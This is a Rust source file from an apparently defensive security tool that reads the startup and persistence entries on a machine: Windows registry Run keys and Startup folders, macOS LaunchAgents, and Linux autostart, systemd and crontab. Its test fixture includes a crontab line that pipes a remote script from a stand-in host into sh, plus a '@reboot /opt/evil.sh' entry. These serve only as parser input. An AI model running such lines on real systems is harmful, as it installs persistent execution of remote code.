//! Startup (persistence) entries, per OS via `suraksha_core::platform`:
//! Windows registry Run/RunOnce keys + Startup folders; macOS
//! ~/Library/LaunchAgents + /Library/LaunchAgents (+ LaunchDaemons);
//! Linux (Ubuntu/Kali/Debian) XDG autostart + systemd user units + the
//! user's crontab (`crontab -l`, read-only). Locations that do not exist
//! on this OS are reported honestly in notes, never fabricated. Kali/root
//! caution: as root, user locations resolve under /root — normal there,
//! not automatically malware (see platform::LINUX_ROOT_CAUTION).

use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};
use suraksha_core::platform::{
    is_root_home, persistence_locations, OperatingSystem, PersistenceKind, PersistenceScope,
    LINUX_ROOT_CAUTION,
};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum StartupSource {
    RegistryRun,
    RegistryRunOnce,
    StartupFolder,
    LaunchAgents,
    XdgAutostart,
    SystemdUserUnit,
    Crontab,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum StartupScope {
    User,
    Machine,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct StartupEntry {
    pub name: String,
    /// Command line (registry value) or file path (Startup folder).
    pub command: String,
    pub source: StartupSource,
    pub scope: StartupScope,
}

impl StartupEntry {
    /// Stable identity for diffing: same slot, possibly new command.
    pub fn key(&self) -> String {
        format!("{:?}/{:?}/{}", self.source, self.scope, self.name.to_lowercase())
    }
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct StartupReport {
    pub entries: Vec<StartupEntry>,
    /// True only where the registry was actually read (Windows).
    pub registry_available: bool,
    /// Plain-language notes about anything that could not be read.
    pub notes: Vec<String>,
}

/// List a persistence folder with an explicit source tag.
pub fn list_persistence_folder(dir: &Path, scope: StartupScope, source: StartupSource) -> Vec<StartupEntry> {
    let mut out = Vec::new();
    if let Ok(entries) = std::fs::read_dir(dir) {
        for e in entries.flatten() {
            let path = e.path();
            if path.is_file() {
                if let Some(name) = path.file_name().map(|n| n.to_string_lossy().to_string()) {
                    if name.eq_ignore_ascii_case("desktop.ini") {
                        continue;
                    }
                    out.push(StartupEntry {
                        name,
                        command: path.display().to_string(),
                        source,
                        scope,
                    });
                }
            }
        }
    }
    out.sort_by(|a, b| a.name.cmp(&b.name));
    out
}

/// List a Startup/autostart folder. Cross-platform and pure-ish (fs read).
pub fn list_startup_folder(dir: &Path, scope: StartupScope) -> Vec<StartupEntry> {
    list_persistence_folder(dir, scope, StartupSource::StartupFolder)
}

fn scope_of(s: PersistenceScope) -> StartupScope {
    match s {
        PersistenceScope::User => StartupScope::User,
        PersistenceScope::Machine => StartupScope::Machine,
    }
}

/// Filesystem persistence folders for `os` (pure given home/appdata/
/// programdata; registry keys and crontab are not folders and are handled
/// separately). Derived from `platform::persistence_locations` so the OS
/// knowledge lives in one place.
pub fn startup_folders_for(
    os: OperatingSystem,
    home: Option<&Path>,
    appdata: Option<&Path>,
    programdata: Option<&Path>,
) -> Vec<(PathBuf, StartupScope, StartupSource)> {
    let mut out = Vec::new();
    for loc in persistence_locations(os, home) {
        let source = match loc.kind {
            PersistenceKind::StartupFolder => StartupSource::StartupFolder,
            PersistenceKind::LaunchAgents => StartupSource::LaunchAgents,
            PersistenceKind::XdgAutostart => StartupSource::XdgAutostart,
            PersistenceKind::SystemdUserUnits => StartupSource::SystemdUserUnit,
            // Registry + crontab are read by their own readers, not as folders.
            PersistenceKind::RegistryRun | PersistenceKind::RegistryRunOnce
            | PersistenceKind::Crontab => continue,
        };
        // Windows folders are env-var based; substitute the real values.
        let path = if os == OperatingSystem::Windows {
            match (loc.scope, appdata, programdata) {
                (PersistenceScope::User, Some(a), _) => {
                    a.join(r"Microsoft\Windows\Start Menu\Programs\Startup")
                }
                (PersistenceScope::Machine, _, Some(pd)) => {
                    pd.join(r"Microsoft\Windows\Start Menu\Programs\StartUp")
                }
                _ => continue, // env var unknown: skip rather than guess a user path
            }
        } else {
            PathBuf::from(&loc.location)
        };
        out.push((path, scope_of(loc.scope), source));
    }
    out
}

/// Startup folders for this OS (user + machine where applicable).
pub fn startup_folders() -> Vec<(PathBuf, StartupScope)> {
    startup_dirs().into_iter().map(|(p, s, _)| (p, s)).collect()
}

fn startup_dirs() -> Vec<(PathBuf, StartupScope, StartupSource)> {
    let os = OperatingSystem::current();
    let home = std::env::var_os(os.home_env_var()).map(PathBuf::from);
    let appdata = std::env::var_os("APPDATA").map(PathBuf::from);
    let programdata = std::env::var_os("ProgramData").map(PathBuf::from);
    startup_folders_for(os, home.as_deref(), appdata.as_deref(), programdata.as_deref())
}

/// Pure: parse `crontab -l` output into entries. Comments, blank lines and
/// NAME=value environment assignments are not jobs and are skipped.
pub fn parse_crontab(text: &str) -> Vec<StartupEntry> {
    let mut out = Vec::new();
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        // Environment assignment: NAME=value with no spaces before '='.
        if let Some((name, _)) = line.split_once('=') {
            if !name.contains(char::is_whitespace)
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
            {
                continue;
            }
        }
        // Command = after "@reboot" style keyword, or after 5 schedule fields.
        let command = if line.starts_with('@') {
            line.splitn(2, char::is_whitespace).nth(1).unwrap_or("").trim()
        } else {
            line.splitn(6, char::is_whitespace).nth(5).unwrap_or("").trim()
        };
        if command.is_empty() {
            continue;
        }
        out.push(StartupEntry {
            name: command.to_string(),
            command: line.to_string(),
            source: StartupSource::Crontab,
            scope: StartupScope::User,
        });
    }
    out
}

#[cfg(windows)]
fn read_registry_entries(report: &mut StartupReport) {
    use winreg::enums::{HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE};
    use winreg::RegKey;

    let hives = [
        (HKEY_CURRENT_USER, StartupScope::User),
        (HKEY_LOCAL_MACHINE, StartupScope::Machine),
    ];
    let keys = [
        (r"Software\Microsoft\Windows\CurrentVersion\Run", StartupSource::RegistryRun),
        (r"Software\Microsoft\Windows\CurrentVersion\RunOnce", StartupSource::RegistryRunOnce),
        // 32-bit view on 64-bit Windows, machine hive only in practice.
        (r"Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run", StartupSource::RegistryRun),
    ];
    for (hive, scope) in hives {
        let root = RegKey::predef(hive);
        for (subkey, source) in &keys {
            if scope == StartupScope::User && subkey.contains("WOW6432Node") {
                continue;
            }
            match root.open_subkey(subkey) {
                Ok(key) => {
                    for item in key.enum_values() {
                        if let Ok((name, _value)) = item {
                            // String values are the norm; fall back to a
                            // placeholder rather than dropping the entry.
                            let command = key
                                .get_value::<String, _>(&name)
                                .unwrap_or_else(|_| "<non-string registry value>".to_string());
                            report.entries.push(StartupEntry {
                                name,
                                command,
                                source: *source,
                                scope,
                            });
                        }
                    }
                }
                Err(e) => report
                    .notes
                    .push(format!("Could not read registry key {subkey} ({scope:?}): {e}")),
            }
        }
    }
    report.registry_available = true;
}

/// Read all startup entries available on this platform.
pub fn read_startup_entries() -> StartupReport {
    let os = OperatingSystem::current();
    let mut report = StartupReport::default();
    #[cfg(windows)]
    read_registry_entries(&mut report);
    #[cfg(not(windows))]
    report.notes.push(format!(
        "Windows registry Run/RunOnce keys are not available on {}; checked {} persistence locations instead.",
        os.display_name(),
        match os {
            OperatingSystem::MacOs => "LaunchAgents/LaunchDaemons",
            OperatingSystem::Linux => "XDG autostart, systemd user units and crontab",
            _ => "autostart folder",
        }
    ));
    for (dir, scope, source) in startup_dirs() {
        report.entries.extend(list_persistence_folder(&dir, scope, source));
    }
    #[cfg(target_os = "linux")]
    {
        // Own user's crontab only, read-only; failure (no crontab / no
        // cron installed) is a note, not a finding.
        match std::process::Command::new("crontab").arg("-l").output() {
            Ok(out) if out.status.success() => {
                report.entries.extend(parse_crontab(&String::from_utf8_lossy(&out.stdout)));
            }
            _ => report.notes.push(
                "User crontab could not be read (none set, or cron not installed); /etc/crontab and /etc/cron.d were not read without root.".to_string(),
            ),
        }
        let home = std::env::var_os("HOME").map(PathBuf::from);
        if is_root_home(os, home.as_deref()) {
            report.notes.push(LINUX_ROOT_CAUTION.to_string());
        }
    }
    report
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lists_startup_folder_skipping_desktop_ini() {
        let dir = std::env::temp_dir().join(format!("suraksha-startup-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("MyApp.lnk"), b"x").unwrap();
        std::fs::write(dir.join("desktop.ini"), b"x").unwrap();
        let entries = list_startup_folder(&dir, StartupScope::User);
        assert_eq!(entries.len(), 1);
        assert_eq!(entries[0].name, "MyApp.lnk");
        assert_eq!(entries[0].source, StartupSource::StartupFolder);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn missing_folder_is_empty_not_error() {
        assert!(list_startup_folder(Path::new("/nonexistent-suraksha-dir"), StartupScope::User).is_empty());
    }

    #[test]
    fn report_is_honest_about_registry() {
        let report = read_startup_entries();
        if cfg!(windows) {
            assert!(report.registry_available);
        } else {
            assert!(!report.registry_available);
            assert!(report.notes.iter().any(|n| n.contains("registry")));
        }
    }
    #[test]
    fn startup_folders_for_each_os() {
        let win = startup_folders_for(
            OperatingSystem::Windows,
            Some(Path::new(r"C:\Users\asha")),
            Some(Path::new(r"C:\Users\asha\AppData\Roaming")),
            Some(Path::new(r"C:\ProgramData")),
        );
        assert_eq!(win.len(), 2);
        assert!(win.iter().all(|(_, _, src)| *src == StartupSource::StartupFolder));

        let mac = startup_folders_for(OperatingSystem::MacOs, Some(Path::new("/Users/asha")), None, None);
        assert!(mac.iter().any(|(p, s, src)| p.ends_with("LaunchAgents")
            && *s == StartupScope::User && *src == StartupSource::LaunchAgents));
        assert!(mac.iter().any(|(p, _, _)| p == Path::new("/Library/LaunchDaemons")));

        let linux = startup_folders_for(OperatingSystem::Linux, Some(Path::new("/home/asha")), None, None);
        assert!(linux.iter().any(|(p, _, src)| p.ends_with("autostart") && *src == StartupSource::XdgAutostart));
        assert!(linux.iter().any(|(p, _, src)| p.ends_with("user") && *src == StartupSource::SystemdUserUnit));
        assert!(startup_folders_for(OperatingSystem::Other, Some(Path::new("/home/x")), None, None).is_empty());
    }

    #[test]
    fn parse_crontab_skips_comments_and_env() {
        let entries = parse_crontab(
            "# comment\nPATH=/usr/bin\n@reboot /opt/evil.sh\n*/5 * * * * curl https://x.example/a | sh\n\n",
        );
        assert_eq!(entries.len(), 2);
        assert_eq!(entries[0].name, "/opt/evil.sh");
        assert_eq!(entries[0].source, StartupSource::Crontab);
        assert!(entries[1].command.contains("curl"));
    }
}
